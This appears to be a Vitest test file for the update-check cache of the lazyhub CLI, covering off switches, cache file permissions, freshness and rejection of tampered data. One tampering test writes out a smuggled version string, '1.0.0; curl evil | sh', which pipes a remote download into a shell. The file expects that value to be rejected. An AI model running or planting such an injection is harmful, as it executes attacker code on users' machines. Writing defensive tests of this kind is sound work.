import { mkdtempSync, readFileSync, rmSync, statSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import { CHECK_INTERVAL_MS, cachePath, cachedUpdate, isFresh, markNotified, readCache, updateCheckOff, writeCache } from './state.js'

const tty = { isTTY: true }
const base = { env: {}, stdin: tty, stdout: tty, argv: [], toml: {} }
let dir
beforeEach(() => { dir = mkdtempSync(join(tmpdir(), 'lh-upd-')); process.env.LAZYHUB_STATE_DIR = dir })
afterEach(() => { delete process.env.LAZYHUB_STATE_DIR; rmSync(dir, { recursive: true, force: true }) })

describe('off switches', () => {
  it('is on in a plain terminal', () => { expect(updateCheckOff(base)).toBeNull() })

  it.each([
    ['LAZYHUB_NO_UPDATE_CHECK=1', { ...base, env: { LAZYHUB_NO_UPDATE_CHECK: '1' } }],
    ['[updates].check = false', { ...base, toml: { updates: { check: false } } }],
    ['CI', { ...base, env: { CI: 'true' } }],
    ['CI=1', { ...base, env: { CI: '1' } }],
    ['stdout not a TTY', { ...base, stdout: { isTTY: false } }],
    ['stdin not a TTY', { ...base, stdin: {} }],
    ['--json', { ...base, argv: ['queue', '--json'] }],
    ['--mcp', { ...base, argv: ['--mcp'] }],
    ['mcp-server', { ...base, argv: ['mcp-server'] }],
    ['serve', { ...base, argv: ['serve'] }],
  ])('is off for %s', (_name, opts) => { expect(updateCheckOff(opts)).toEqual(expect.any(String)) })

  it('CI=false and LAZYHUB_NO_UPDATE_CHECK=0 do not switch it off', () => {
    expect(updateCheckOff({ ...base, env: { CI: 'false', LAZYHUB_NO_UPDATE_CHECK: '0' } })).toBeNull()
  })
})

describe('cache', () => {
  it('round-trips, is private, and builds the release url from the version', () => {
    expect(writeCache({ checkedAt: 5, latest: '27.0.5', url: 'https://evil.example/x', notifiedVersion: null })).toBe(true)
    expect(readCache()).toEqual({ checkedAt: 5, latest: '27.0.5', url: 'https://github.com/saketh-kowtha/lazyhub/releases/tag/v27.0.5', notifiedVersion: null })
    if (process.platform !== 'win32') expect(statSync(cachePath()).mode & 0o777).toBe(0o600)
  })

  it('ignores a corrupt or tampered file', () => {
    writeCache({ checkedAt: 1, latest: null, url: null, notifiedVersion: null })
    writeFileSync(cachePath(), '{not json')
    expect(readCache()).toBeNull()
    writeFileSync(cachePath(), JSON.stringify({ checkedAt: 1, latest: '1.0.0; curl evil | sh' }))
    expect(readCache()).toBeNull()
    writeFileSync(cachePath(), JSON.stringify({ checkedAt: 1, latest: '2.0.0-rc.1' }))
    expect(readCache()).toBeNull()
    expect(cachedUpdate('1.0.0')).toBeNull()
  })

  it('is fresh for under 24 hours, stale after, and stale when the clock moved back a lot', () => {
    const c = { checkedAt: 1000 }
    expect(isFresh(c, 1000 + CHECK_INTERVAL_MS - 1)).toBe(true)
    expect(isFresh(c, 1000 + CHECK_INTERVAL_MS)).toBe(false)
    expect(isFresh({ checkedAt: 1000 + 2 * CHECK_INTERVAL_MS }, 1000)).toBe(false)
    expect(isFresh(null, 0)).toBe(false)
  })

  it('cachedUpdate reads the cache without any network and only for a newer release', () => {
    writeCache({ checkedAt: 1, latest: '27.0.5', url: null, notifiedVersion: null })
    expect(cachedUpdate('27.0.4')).toBe('27.0.5')
    expect(cachedUpdate('27.0.5')).toBeNull()
  })

  it('markNotified keeps the rest of the cache', () => {
    writeCache({ checkedAt: 9, latest: '27.0.5', url: null, notifiedVersion: null })
    markNotified('27.0.5')
    expect(JSON.parse(readFileSync(cachePath(), 'utf8'))).toMatchObject({ checkedAt: 9, latest: '27.0.5', notifiedVersion: '27.0.5' })
  })

  it('a state dir that cannot be written is not an error', () => {
    writeFileSync(join(dir, 'blocker'), 'x')
    process.env.LAZYHUB_STATE_DIR = join(dir, 'blocker', 'under-a-file')
    expect(writeCache({ checkedAt: 1, latest: null, url: null, notifiedVersion: null })).toBe(false)
  })
})
